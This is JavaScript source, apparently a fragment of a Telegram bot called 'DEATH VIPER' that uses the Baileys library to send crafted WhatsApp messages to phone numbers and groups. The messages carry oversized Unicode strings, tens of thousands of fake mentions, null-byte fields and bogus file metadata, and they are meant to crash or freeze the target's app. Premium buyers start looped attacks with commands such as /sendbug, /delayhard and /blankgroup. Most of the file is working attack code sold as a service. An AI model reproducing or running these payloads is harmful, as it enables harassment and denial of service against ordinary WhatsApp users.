                  author: "\x10".repeat(1000),
                  artistAttribution: "https://t.me/xangelxy",
                  isExplicit: true
                }
              }
            ]
          }

        }
      }
    }
  });

  await sock.relayMessage(target, Msg.message, {
    messageId: Msg.key.id
  });
}

async function memekone(target) {
  // Pastikan target tersedia sebelum eksekusi
  if (!target) return console.error("Target JID tidak ditentukan!");

  await sock.relayMessage(target, {
    galaxy_message: {
      message: {
        interactiveMessage: {
          header: {
            documentMessage: {
              url: "https://mmg.whatsapp.net/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0&mms3=true",
              mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
              fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
              fileLength: "9999999999999",
              pageCount: 1316134911,
              mediaKey: "45P/d5blzDp2homSAvn86AaCzacZvOBYKO8RDkx5Zec=",
              fileName: "Hika.nets.clooud._com",
              fileEncSha256: "LEodIdRH8WvgW6mHqzmPd+3zSR61fXJQMjf3zODnHVo=",
              directPath: "/v/t62.7119-24/30958033_897372232245492_2352579421025151158_n.enc?ccb=11-4&oh=01_Q5AaIOBsyvz-UZTgaU-GUXqIket-YkjY-1Sg28l04ACsLCll&oe=67156C73&_nc_sid=5e03e0",
              mediaKeyTimestamp: "1726867151",
              contactVcard: true,
              jpegThumbnail: ""
            },
            hasMediaAttachment: true
          },
          body: {
            text: "\n\nMbape Approvedd\n\n" + 'ꦽ'.repeat(30000) + "@13135550202".repeat(15000)
          },
          nativeFlowMessage: {
            buttons: [{
              name: "cta_url",
              buttonParamsJson: JSON.stringify({ display_text: 'DocuXDelayGatau', url: "https://t.me/Hika" })
            }, {
              name: "call_permission_request",
              buttonParamsJson: "{}"
            }],
            messageParamsJson: "{}"
          },
          contextInfo: {
            mentionedJid: ["13135550202@s.whatsapp.net", ...Array.from({
              length: 30000
            }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net")],
            forwardingScore: 1,
            isForwarded: true,
            fromMe: false,
            participant: "0@s.whatsapp.net",
            remoteJid: "status@broadcast",
            quotedMessage: {
              documentMessage: {
                url: "https://mmg.whatsapp.net/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                mimetype: "application/vnd.openxmlformats-officedocument.presentationml.presentation",
                fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
                fileLength: "9999999999999",
                pageCount: 1316134911,
                mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
                fileName: "Hika.folder.undefined.file.UgetUget",
                fileEncSha256: "wAzguXhFkO0y1XQQhFUI0FJhmT8q7EDwPggNb89u+e4=",
                directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc?ccb=11-4&oh=01_Q5AaIC-Lp-dxAvSMzTrKM5ayF-t_146syNXClZWl3LMMaBvO&oe=66F0EDE2&_nc_sid=5e03e0",
                mediaKeyTimestamp: "1724474503",
                contactVcard: true,
                thumbnailDirectPath: "/v/t62.36145-24/13758177_1552850538971632_7230726434856150882_n.enc?ccb=11-4&oh=01_Q5AaIBZON6q7TQCUurtjMJBeCAHO6qa0r7rHVON2uSP6B-2l&oe=669E4877&_nc_sid=5e03e0",
                thumbnailSha256: "njX6H6/YF1rowHI+mwrJTuZsw0n4F/57NaWVcs85s6Y=",
                thumbnailEncSha256: "gBrSXxsWEaJtJw4fweauzivgNm2/zdnJ9u1hZTxLrhE=",
                jpegThumbnail: ""
              }
            }
          }
        }
      }
    }
  }, {
    // PERBAIKAN DI SINI:
    messageId: sock.generateMessageTag(), // Menggunakan tag otomatis lebih aman
    fromMe: true, 
    participant: target // Mengisi langsung dengan string JID, bukan { jid: target }
  });
}


async function ArchiveForcloseMaybetT(sock, target) {
  const { generateWAMessageFromContent } = (await import('@whiskeysockets/baileys')).default;

  const Msg = await generateWAMessageFromContent(target, {
    viewOnceMessage: {
      message: {
        productMessage: {
          product: {
            productImage: {
              url: "https://mmg.whatsapp.net/o1/v/t24/f2/m231/AQNVVr96P2W2N6c2cWRXcRus7roBnJsAsj_DdImpCHGGMkqCTkwvpAuB7rd8IzTMFsenSI8bwq5v7C4_gCAZVUNY_aO-do-JVWcmCR1E4A?ccb=9-4&oh=01_Q5Aa3AFfmMdvZTkuDpy0g_3HpiCYo-g7sxug_OZv__Pz3YX4eg&oe=694013D5&_nc_sid=e6ed6c&mms3=true",
              mimetype: "image/jpeg",
              fileSha256: Buffer.from("/9OqehnTXlXT3BjmOSACk/6PA2YDD/LPI1rxiGARzIA=", 'base64'),
              fileLength: "1332709",
              height: 9999,
              width: 99999,
              mediaKey: Buffer.from("MBrUCtMvEYCXNxw2TLsPyUfPrIOxCV5b3TprGyU7LiA=", 'base64'),
              fileEncSha256: Buffer.from("GrCugonhvozxlTdX0uf0wfKvYTnXzeFVLb6Fw8V5eNc=", 'base64'),
              directPath: "/o1/v/t24/f2/m231/AQNVVr96P2W2N6c2cWRXcRus7roBnJsAsj_DdImpCHGGMkqCTkwvpAuB7rd8IzTMFsenSI8bwq5v7C4_gCAZVUNY_aO-do-JVWcmCR1E4A?ccb=9-4&oh=01_Q5Aa3AFfmMdvZTkuDpy0g_3HpiCYo-g7sxug_OZv__Pz3YX4eg&oe=694013D5&_nc_sid=e6ed6c",
              mediaKeyTimestamp: "1763027544",
              jpegThumbnail: null,
              scanLengths: [3868, 15516, 2975, 10686],
              midQualityFileSha256: Buffer.from("HWw9tUG2Ua+mMyq4OIl9Qm5NU0+8Nb/Ro2Ir2jGjfYQ=", 'base64')
            },
            productId: "25083871484575184",
            title: "INFINITY",
            currencyCode: "IDR",
            priceAmount1000: "25000000",
            productImageCount: 1,
            salePriceAmount1000: "20000000"
          },
          contextInfo: {
            mentionedJid: Array.from({ length: 2000 }, (_, p) => `6285983729${p + 1}@s.whatsapp.net`),
            remoteJid: "M B A P E",
            statusAttributions: [
              {
                type: "STATUS_MENTION",
                music: {
                  authorName: "mbape",
                  songId: "1137812656623908",
                  title: "\0".repeat(1000),
                  author: "\x10".repeat(1000),
                  artistAttribution: "https://t.me/MbapeGnteng",
                  isExplicit: true
                }
              }
            ]
          }
        }
      }
    }
  }, { userJid: sock.user.id, quoted: null });
  await sock.relayMessage(target, Msg.message, {
    messageId: Msg.key.id
  });
}
//------------------------------------------------------------------------------------------------------------------------------\\

const keyboardIntervals = {};

function randomColor() {
  const colors = [

    [
      [
        { text: "Xbugs", callback_data: "trashmenu", style: "primary", icon_custom_emoji_id: "5350482910883375411" },
        { text: "Xsettinngs", callback_data: "menu", style: "primary", icon_custom_emoji_id: "6097881360112816903" }
      ],
      [
        { text: "Developers", url: "https://t.me/hamalowhhh", style: "primary", icon_custom_emoji_id: "6098239916867588854" }
      ]
    ],

    [
      [
        { text: "Xbugs", callback_data: "trashmenu", style: "danger", icon_custom_emoji_id: "5350482910883375411" },
        { text: "Xsettinngs", callback_data: "menu", style: "danger", icon_custom_emoji_id: "6097881360112816903" }
      ],
      [
        { text: "Developers", url: "https://t.me/hamalowhhh", style: "danger", icon_custom_emoji_id: "6098239916867588854" }
      ]
    ],

    [
      [
        { text: "Xbugs", callback_data: "trashmenu", style: "success", icon_custom_emoji_id: "5350482910883375411" },
        { text: "Xsettinngs", callback_data: "menu", style: "success", icon_custom_emoji_id: "6097881360112816903" }
      ],
      [
        { text: "Developers", url: "https://t.me/hamalowhhh", style: "success", icon_custom_emoji_id: "6098239916867588854" }
      ]
    ]

  ];

  return colors[Math.floor(Math.random() * colors.length)];
}

function startBlink(chatId, messageId) {

  if (keyboardIntervals[chatId]) {
    clearInterval(keyboardIntervals[chatId]);
  }

  keyboardIntervals[chatId] = setInterval(async () => {

    try {

      await bot.editMessageReplyMarkup(
        { inline_keyboard: randomColor() },
        {
          chat_id: chatId,
          message_id: messageId
        }
      );

    } catch {}
  }, 1000);
}

function stopBlink(chatId) {

  if (keyboardIntervals[chatId]) {
    clearInterval(keyboardIntervals[chatId]);
    delete keyboardIntervals[chatId];
  }
}

function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString());
}

bot.onText(/\/start/, async (msg) => {

  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  const runtime = getBotRuntime();
  const premiumStatus = getPremiumStatus(senderId);

  const developer = "@hamalowhhh";
  const version = "1.0";
  const platform = "telegram";

  const randomImage = getRandomImage();

  const sent = await bot.sendPhoto(chatId, randomImage, {

    caption: `
\`\`\`javascript
𝐃𝐄𝐀𝐓𝐇 𝐕𝐈𝐏𝐄𝐑
⎔ Developer  : ${developer}
⎔ Version    : ${version}
⎔ Platform   : ${platform}

𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍
⎔ Runtime: ${runtime}
⎔ Premium Status: ${premiumStatus}
# sᴇʟᴇᴄᴛ ᴛʜᴇ ʙᴜᴛᴛᴏɴ ᴛᴏ sʜᴏᴡ ᴍᴇɴᴜ
\`\`\`
`,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: randomColor()
    }
  });
  startBlink(chatId, sent.message_id);
});

bot.on("callback_query", async (query) => {

  const chatId = query.message.chat.id;
  const messageId = query.message.message_id;
  
  const developer = "@hamalowhhh";
  const version = "1.0";
  const platform = "telegram";

  await bot.answerCallbackQuery(query.id);

  let caption = "";
  let keyboard = [];

  /* ================= BUG MENU ================= */

  if (query.data === "trashmenu") {

    stopBlink(chatId);

    caption = `
\`\`\`javascript
𝐃𝐄𝐀𝐓𝐇 𝐕𝐈𝐏𝐄𝐑 𝐁𝐔𝐆𝐒
┏─────────────────┓
╔   IPHONE BUGS 
│/ioshold
║/iphonedelay
│/iosjammer
┗━━━━━━━━━━━━━━━⬡

╔─═⊱ ANDORID BUGS
│/intersOrder
║/inTs
┗━━━━━━━━━━━━━━━⬡

╔─═⊱ DRAIN KOUTA
│/buldozer
┗━━━━━━━━━━━━━━━⬡
\`\`\`
`;

    keyboard = [
      [
        { text: "Next", callback_data: "trashmenu2" },
        { text: "Back", callback_data: "back_to_main" }
      ]
    ];

  }

  /* ================= BUG MENU 2 ================= */

  else if (query.data === "trashmenu2") {

    stopBlink(chatId);

    caption = `
\`\`\`javascript
𝐃𝐄𝐀𝐓𝐇 𝐕𝐈𝐏𝐄𝐑 𝐁𝐔𝐆𝐒
┏────────────────┓
╔─═⊱ IPHONE BUGS 
│/ioshold
║/iphonedelay
│/iosjammer
┗━━━━━━━━━━━━━━━⬡

╔─═⊱ ANDORID BUGS
│/intersOrder
║/inTs
┗━━━━━━━━━━━━━━━⬡

╔─═⊱ DRAIN KOUTA
│/buldozer
┗━━━━━━━━━━━━━━━⬡
\`\`\`
`;

    keyboard = [
      [
        { text: "Back", callback_data: "trashmenu" }
      ]
    ];

  }

  /* ================= SETTINGS MENU ================= */

  else if (query.data === "menu") {

    stopBlink(chatId);

    caption = `
\`\`\`javascript
𝐃𝐄𝐀𝐓𝐇 𝐕𝐈𝐏𝐄𝐑
⎔ Developer  : ${developer}
⎔ Version    : ${version}
⎔ Platform   : ${platform}
⎔ type script : Bebas spam bugs 

╔─═⊱ Custome Bug
│/sendbug
┗━━━━━━━━━━━━━━⬡
╔─═⊱ AKSES DEVELOPER
│/addowner 
║/delowner 
│/addadmin 
║/deladmin 
│/addprem 
║/delprem
│/setcd 
║/addsender
│/listbot
┗━━━━━━━━━━━━━━⬡
╔─═⊱ AKSES OWNER
│/addadmin
║/deladmin
│/addprem 
║/delprem
│/setcd 
║/addsender
│/listbot
┗━━━━━━━━━━━━━━⬡
╔─═⊱ AKSES ADMIN
│/addprem
║/delprem
│/setcd
║/addsender
│/listbot
┗━━━━━━━━━━━━━━━⬡
\`\`\`
`;

    keyboard = [
      [
        { text: "Back", callback_data: "back_to_main" }
      ]
    ];

  }

  /* ================= BACK TO MAIN ================= */

  else if (query.data === "back_to_main") {

    const runtime = getBotRuntime();
    const premiumStatus = getPremiumStatus(query.from.id);

    caption = `
\`\`\`javascript
𝐃𝐄𝐀𝐓𝐇 𝐕𝐈𝐏𝐄𝐑
⎔ Developer  : ${developer}
⎔ Version    : ${version}
⎔ Platform   : ${platform}

𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍
⎔ Runtime: ${runtime}
⎔ Premium Status: ${premiumStatus}
# sᴇʟᴇᴄᴛ ᴛʜᴇ ʙᴜᴛᴛᴏɴ ᴛᴏ sʜᴏᴡ ᴍᴇɴᴜ
\`\`\`
`;

    keyboard = randomColor();

    await bot.editMessageCaption(caption, {
      chat_id: chatId,
      message_id: messageId,
      parse_mode: "Markdown",
      reply_markup: { inline_keyboard: keyboard }
    });

    startBlink(chatId, messageId);

    return;
  }

  await bot.editMessageCaption(caption, {
    chat_id: chatId,
    message_id: messageId,
    parse_mode: "Markdown",
    reply_markup: { inline_keyboard: keyboard }
  });

});
//=======CASE BUG=========//
bot.onText(/\/delayhard (\d+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const targetNumber = match[1];
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;
  const randomImage = getRandomImage();
  const userId = msg.from.id;
  const username = msg.from.username ? `@${msg.from.username}` : "Tidak ada";
  const cooldown = checkCooldown(userId);

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `Jeda dulu ya kakakk! ${cooldown} .`);
  }

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: `
BUY AKSES DULU SONO SAMA SAT 
`,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: "𝐎𝐖𝐍𝐄𝐑",
              url: "https://t.me/hamalowhhh",
            },
          ],
        ],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /addsender 62xxx"
      );
    }

    if (cooldown > 0) {
      return bot.sendMessage(
        chatId,
        `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`
      );
    }

    const sentMessage = await bot.sendMessage(
  chatId,
  `
<pre>
#𝗦𝗨𝗞𝗦𝗘𝗦 𝗞𝗜𝗥𝗜𝗠 𝗕𝗨𝗚
</pre>
◇ 𝐎𝐖𝐍𝐄𝐑 : @hamalowhhh
◇ 𝐏𝐄𝐍𝐆𝐈𝐑𝐈𝐌 𝐁𝐔𝐆 : ${username}
◇ 𝐄𝐅𝐄𝐊 𝐁𝐔𝐆 : DELAY HARD
◇ 𝐊𝐎𝐑𝐁𝐀𝐍 : ${formattedNumber}
NOTE: JEDA 20 MENIT AGAR SENDER BUG TIDAK CEPET COPOT/OVERHEAT
`,
  { parse_mode: "HTML" }
);

    let count = 0;

    console.log("\x1b[32m[PROCES MENGIRIM BUG]\x1b[0m TUNGGU HINGGA SELESAI");
    for (let i = 0; i < 100; i++) {
      await ArchiveForcloseMaybetT(sock, jid);
      await sleep(300);
      await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
      console.log(
        chalk.red(
          `[ALTEIR] BUG Processing ${count}/100 Loop ke ${formattedNumber}`
        )
      );
      count++;
    }
    console.log("\x1b[32m[SUCCESS]\x1b[0m Bug berhasil dikirim! 🚀");

    await bot.editMessageText(
  `
<pre>
#𝗦𝗨𝗞𝗦𝗘𝗦 𝗞𝗜𝗥𝗜𝗠 𝗕𝗨𝗚
</pre>
◇ 𝐎𝐖𝐍𝐄𝐑 : @hamalowhhh
◇ 𝐏𝐄𝐍𝐆𝐈𝐑𝐈𝐌 𝐁𝐔𝐆 : ${username}
◇ 𝐄𝐅𝐄𝐊 𝐁𝐔𝐆 : DELAY HARD
◇ 𝐊𝐎𝐑𝐁𝐀𝐍 : ${formattedNumber}
NOTE: JEDA 20 MENIT AGAR SENDER BUG TIDAK CEPET COPOT/OVERHEAT
`,
{
  chat_id: chatId,
  message_id: sentMessage.message_id,
  parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "SUCCES BUG❗", url: `https://wa.me/${formattedNumber}` }],
          ],
        },
      }
    );

  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});


// Customr BUG
function createBugSuccessMessage(targetNumber, bugType, date) {
    return `
<blockquote>⬡═―—⊱「 DEATH VIPER 」⊰―—═⬡</blockquote>

◉ Target : ${targetNumber}
◉ Type Bug : ${bugType}
◉ Status : Successfully Send
◉ Date Now : ${date}

<blockquote>⸙ Spam Free at will</blockquote>`
}

function createCheckButton(targetNumber) {
    return {
        inline_keyboard: [
            [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${targetNumber}` }]
        ]
    }
}

bot.onText(/\/sendbug(?:\s+(\d+))?/, async (msg, match) => {
  try {
    const chatId = msg.chat.id
    const senderId = msg.from.id // Menggunakan senderId secara konsisten
    const randomImage = getRandomImage();
    
    if (
      !premiumUsers.some(
        (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
      )
    ) {
      return bot.sendPhoto(chatId, randomImage, {
        caption: `\nBUY AKSES DULU SONO SAMA SAT IMUT\n`,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐎𝐖𝐍𝐄𝐑", url: "https://t.me/hamalowhhh" }],
          ],
        },
      });
    }

    if (!match || !match[1]) {
      return bot.sendMessage(
        chatId,
        "🪧 ☇ Format Valid : /sendbug 628xxx",
        {
          parse_mode: "HTML",
          reply_to_message_id: msg.message_id
        }
      )
    }

    const targetNumber = match[1]
    const formattedNumber = targetNumber.replace(/[^0-9]/g, "")
    const target = `${formattedNumber}@s.whatsapp.net`

    // Perbaikan: Ganti fromId menjadi senderId agar tidak undefined
    const cooldown = checkCooldown(senderId)
    if (cooldown > 0) {
      return bot.sendMessage(
        chatId,
        `⏰ ☇ Tunggu ${cooldown} detik sebelum mengirim lagi.`,
        { reply_to_message_id: msg.message_id }
      )
    }

    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ ☇ Tidak ada bot Whatsapp",
        { reply_to_message_id: msg.message_id }
      )
    }

    const userPollData = {
      targetNumber: formattedNumber,
      target: target,
      chatId: chatId,
      messageId: null,
      fromId: senderId
    }

    if (!global.userPollData) global.userPollData = new Map()
    global.userPollData.set(senderId, userPollData)

    const caption = `
<blockquote>SELECT TYPE BUG</blockquote>

◉ Target : ${formattedNumber}
◉ Status : Select Type Bug Dibawah

<blockquote>Note : Setelah Lewat 10 Menit Otomatis Default Ke Type ForceVC</blockquote>`

    const pollMessage = await bot.sendPoll(
      chatId,
      caption,
      ["ForceVC", "ForceCall", "DelayInvis", "Stuckhome", "ForceIPhone"],
      {
        is_anonymous: false,
        allows_multiple_answers: false,
        parse_mode: "HTML",
        reply_to_message_id: msg.message_id
      }
    )

    userPollData.messageId = pollMessage.message_id
    userPollData.pollId = pollMessage.poll.id
    global.userPollData.set(senderId, userPollData)

    const pollChatId = chatId
    const pollMessageId = pollMessage.message_id
    const pollTargetNumber = formattedNumber
    const pollTarget = target
    const pollUserId = senderId
    const savedPollId = pollMessage.poll.id

    setTimeout(async () => {
      try {
        const userData = global.userPollData?.get(pollUserId)
        if (!userData || userData.pollId !== savedPollId) {
          return
        }
        
        const date = getCurrentDate()
        const endCaption = `
<blockquote>⸙ POLLING SELESAI</blockquote>

◉ Target : ${pollTargetNumber}
◉ Status : Waktu habis, menggunakan pilihan default: FORCEVC
◉ Action : Sending Bug...`

        const pollEndMsg = await bot.sendMessage(pollChatId, endCaption, {
          parse_mode: "HTML",
          reply_to_message_id: pollMessageId
        })

        const sendingCaption = `
<blockquote>⸙ SENDING BUG</blockquote>

◉ Bug Type : FORCEVC
◉ Target : ${pollTargetNumber}
◉ Status : Processing...`

        const sendingMsg = await bot.sendMessage(pollChatId, sendingCaption, {
          parse_mode: "HTML"
        })

        setTimeout(async () => {
          try {
            await bot.deleteMessage(pollChatId, pollEndMsg.message_id)
            await bot.deleteMessage(pollChatId, sendingMsg.message_id)
          } catch (deleteErr) {}
        }, 1000)

        global.userPollData.delete(pollUserId)
        await handleForceVC(pollChatId, pollMessageId, pollTargetNumber, pollTarget, date, pollUserId)

      } catch (err) {
        console.error("Poll timer error:", err)
      }
    }, 600000)

  } catch (err) {
    bot.sendMessage(msg.chat.id, `❌ ☇ Error : ${err.message}`, { reply_to_message_id: msg.message_id })
  }
})

bot.on('poll_answer', async (pollAnswer) => {
  try {
    const fromId = pollAnswer.user.id
    const pollId = pollAnswer.poll_id
    const optionIds = pollAnswer.option_ids

    let foundUserData = null
    let foundUserId = null
    
    for (const [userId, userData] of global.userPollData?.entries() || []) {
      if (userData.pollId === pollId) {
        foundUserData = userData
        foundUserId = userId
        break
      }
    }

    if (!foundUserData || optionIds.length === 0) return

    const selectedOption = optionIds[0]
    const bugTypes = ["forcevc", "forcecall", "delayinvis", "stuckhome", "forceiphone"]
    const bugType = bugTypes[selectedOption]

    const { targetNumber, target, chatId, messageId } = foundUserData
    const date = getCurrentDate()

    if (foundUserId) global.userPollData.delete(foundUserId)

    const endCaption = `
<blockquote>⸙ POLLING SELESAI</blockquote>

◉ Target : ${targetNumber}
◉ Bug Terpilih : ${bugType.toUpperCase()}
◉ Status : Sending Bug...`

    const pollEndMsg = await bot.sendMessage(chatId, endCaption, {
      parse_mode: "HTML",
      reply_to_message_id: messageId
    })

    const sendingCaption = `
<blockquote>⸙ SENDING BUG</blockquote>

◉ Bug Type : ${bugType.toUpperCase()}
◉ Target : ${targetNumber}
◉ Status : Processing...`

    const sendingMsg = await bot.sendMessage(chatId, sendingCaption, {
      parse_mode: "HTML"
    })

    setTimeout(async () => {
      try {
        await bot.deleteMessage(chatId, pollEndMsg.message_id)
        await bot.deleteMessage(chatId, sendingMsg.message_id)
      } catch (e) {}
    }, 1000)

    // Perbaikan: Pastikan sock diambil dari session yang aktif
    const sock = sessions.values().next().value; 

    switch (bugType) {
      case 'forcevc':
        await handleForceVC(chatId, messageId, targetNumber, target, date, fromId, sock)
        break
      case 'forcecall':
        await handleForceCall(chatId, messageId, targetNumber, target, date, fromId, sock)
        break
      case 'delayinvis':
        await handleDelayInvis(chatId, messageId, targetNumber, target, date, fromId, sock)
        break
      case 'stuckhome':
        await handleStuckhome(chatId, messageId, targetNumber, target, date, fromId, sock)
        break
      case 'forceiphone':
        await handleForceIPhone(chatId, messageId, targetNumber, target, date, fromId, sock)
        break
    }
  } catch (err) {
    console.error("Poll Answer ERROR:", err)
  }
})

// Perbaikan: Tambahkan parameter 'sock' ke fungsi handle agar tidak error undefined
async function handleForceVC(chatId, messageId, targetNumber, target, date, fromId, sock) {
  const successMessage = createBugSuccessMessage(targetNumber, "ForceVC", date)
  await bot.sendMessage(chatId, successMessage, { parse_mode: "HTML", reply_markup: createCheckButton(targetNumber) })
  
  setTimeout(async () => {
    try {
      if (!sock) return;
      for (let i = 0; i < 35; i++) {
        await VisiFriend(sock, target);
        await new Promise(resolve => setTimeout(resolve, 1500));
        await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
      }
    } catch (err) {}
  }, 100)
}

async function handleForceCall(chatId, messageId, targetNumber, target, date, fromId, sock) {
  const successMessage = createBugSuccessMessage(targetNumber, "ForceCall", date)
  await bot.sendMessage(chatId, successMessage, { parse_mode: "HTML", reply_markup: createCheckButton(targetNumber) })
  
  setTimeout(async () => {
    try {
      if (!sock) return;
      for (let i = 0; i < 100; i++) {
        await OfferXForclose(sock, target);
        await new Promise(resolve => setTimeout(resolve, 500));
        await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
      }
    } catch (err) {}
  }, 100)
}

async function handleDelayInvis(chatId, messageId, targetNumber, target, date, fromId, sock) {
  const successMessage = createBugSuccessMessage(targetNumber, "DelayInvis", date)
  await bot.sendMessage(chatId, successMessage, { parse_mode: "HTML", reply_markup: createCheckButton(targetNumber) })
  
  setTimeout(async () => {
    try {
      if (!sock) return;
      for (let i = 0; i < 10; i++) {
        await CarouselLolipop(sock, target);
        await new Promise(resolve => setTimeout(resolve, 500));
        await Bulldozer(sock, target);
        await new Promise(resolve => setTimeout(resolve, 500));
        await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
      }
    } catch (err) {}
  }, 100)
}

async function handleStuckhome(chatId, messageId, targetNumber, target, date, fromId, sock) {
  const successMessage = createBugSuccessMessage(targetNumber, "Stuckhome", date)
  await bot.sendMessage(chatId, successMessage, { parse_mode: "HTML", reply_markup: createCheckButton(targetNumber) })
  
  setTimeout(async () => {
    try {
      if (!sock) return;
      for (let i = 0; i < 70; i++) {
        await MbaPe(sock, target);
        await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
        await new Promise(resolve => setTimeout(resolve, 500));
      }
    } catch (err) {}
  }, 100)
}

async function handleForceIPhone(chatId, messageId, targetNumber, target, date, fromId, sock) {
  const successMessage = createBugSuccessMessage(targetNumber, "ForceIPhone", date)
  await bot.sendMessage(chatId, successMessage, { parse_mode: "HTML", reply_markup: createCheckButton(targetNumber) })
  
  setTimeout(async () => {
    try {
      if (!sock) return;
      for (let i = 0; i < 300; i++) {
        await exoticsIP(sock, target);
        await new Promise(resolve => setTimeout(resolve, 500));
        await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
      }
    } catch (err) {}
  }, 100)
}
//------------------------------------------------------------------------------------------------------------------------------\\
function extractGroupID(link) {
  try {
    if (link.includes("chat.whatsapp.com/")) {
      return link.split("chat.whatsapp.com/")[1];
    }
    return null;
  } catch {
    return null;
  }
}

bot.onText(/\/blankgroup(?:\s(\d+))?/, async (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const randomImage = getRandomImage();
  const cooldown = checkCooldown(senderId);

  const args = msg.text.split(" ");
  const groupLink = args[1] ? args[1].trim() : null;

  if (cooldown > 0) {
    return bot.sendMessage(chatId, `Jeda dulu ya kakakk! ${cooldown} .`);
  }

  if (
    !premiumUsers.some(
      (user) => user.id === senderId && new Date(user.expiresAt) > new Date()
    )
  ) {
    return bot.sendPhoto(chatId, randomImage, {
      caption: `\`\`\`LU SIAPA? JOIN SALURAN DULU KALO MAU DI KASI AKSES, JANGAN LUPA CHAT SAT\`\`\`
`,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: "𝐒𝐀𝐋𝐔𝐑𝐀𝐍 𝐒𝐀𝐓",
              url: "https://whatsapp.com/channel/0029VbCEE3qJ3jurCMivxm3r",
            },
          ],
        ],
      },
    });
  }

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(
        chatId,
        "❌ Tidak ada bot WhatsApp yang terhubung. Silakan hubungkan bot terlebih dahulu dengan /addsender 62xxx"
      );
    }

    if (!groupLink) {
      return await bot.sendMessage(chatId, `Example: frezegroup <link>`);
    }

    if (cooldown > 0) {
      return bot.sendMessage(
        chatId,
        `Tunggu ${cooldown} detik sebelum mengirim pesan lagi.`
      );
    }

    async function joinAndSendBug(groupLink) {
      try {
        const groupCode = extractGroupID(groupLink);
        if (!groupCode) {
          await bot.sendMessage(chatId, "Link grup tidak valid");
          return false;
        }

        try {
          const groupId = await sock.groupGetInviteInfo(groupCode);

          for (let i = 0; i < 10; i++) {
            await VampireBugIns(groupId.id);
            await test(sock, target);
      await manukdelay(sock, target);
      await ingpisfc(sock, target);
      await DelayHardNgawi(sock, target);
      await delaykntl(sock, target);
      await KingDelayVisible(sock, target);
      await infinitycrash(sock, target);
      await mbutcrashxblank(sock, target); 
      await sleep(1500);
          }
        } catch (error) {
          console.error(`Error dengan bot`, error);
        }
        return true;
      } catch (error) {
        console.error("Error dalam joinAndSendBug:", error);
        return false;
      }
    }

    const success = await joinAndSendBug(groupLink);

    if (success) {
      await bot.sendPhoto(chatId, "https://files.catbox.moe/xdsoj7.jpg", {
        caption: `
\`\`\`
#SUCCES BUG❗
- status : Success
- Link : ${groupLink}
\`\`\`
`,
        parse_mode: "Markdown",
      });
    } else {
      await bot.sendMessage(chatId, "Gagal Mengirim Bug");
    }
  } catch (error) {
    bot.sendMessage(chatId, `❌ Gagal mengirim bug: ${error.message}`);
  }
});


